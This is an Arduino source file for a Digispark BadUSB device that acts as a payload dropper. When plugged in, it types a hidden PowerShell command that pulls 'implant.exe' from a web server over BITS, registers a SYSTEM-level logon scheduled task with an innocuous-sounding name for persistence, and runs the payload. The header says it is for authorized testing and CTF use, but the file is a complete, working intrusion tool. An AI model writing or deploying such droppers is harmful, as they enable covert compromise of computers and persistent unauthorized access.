/*
 * dropper.ino — BITS-based payload dropper with schtasks persistence
 *
 * Config: set WEBSERVER and PAYLOAD below.
 *
 * Chain:
 *   1. Win+R → hidden PS → BITS pull payload to %TEMP%
 *   2. Create a SYSTEM-level logon scheduled task for persistence
 *   3. Execute payload immediately
 *
 * Board: Digispark (Default - 16.5mhz)   Library: DigiKeyboard.h
 * FOR AUTHORIZED TESTING AND CTF ENVIRONMENTS ONLY.
 */

#include "DigiKeyboard.h"
#include "common.h"

#define WEBSERVER  "http://192.168.1.1:8000"
#define PAYLOAD    "implant.exe"
#define TASK_NAME  "SvcUpdateTask"

void setup(void) { pinMode(LED, OUTPUT); DigiKeyboard.sendKeyStroke(0); }

void loop(void) {
    blink(1, 500);

    DigiKeyboard.sendKeyStroke(0);
    DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);
    DigiKeyboard.delay(800);

    /* Single hidden PS window runs all three phases */
    DigiKeyboard.print("powershell -WindowStyle Hidden -NonInteractive -Command \"");
    DigiKeyboard.print("Start-BitsTransfer"
                       " -Source '" WEBSERVER "/" PAYLOAD "'"
                       " -Destination \\\"$env:TEMP\\" PAYLOAD "\\\";"
                       "schtasks /create /tn " TASK_NAME
                       " /tr \\\"\\\"\\\"$env:TEMP\\" PAYLOAD "\\\"\\\"\\\""
                       " /sc onlogon /ru SYSTEM /f 2>$null;"
                       "& \\\"$env:TEMP\\" PAYLOAD "\\\"\"");
    DigiKeyboard.sendKeyStroke(KEY_ENTER);
    DigiKeyboard.delay(3000);

    blink(3, 150);
    for (;;) {}
}
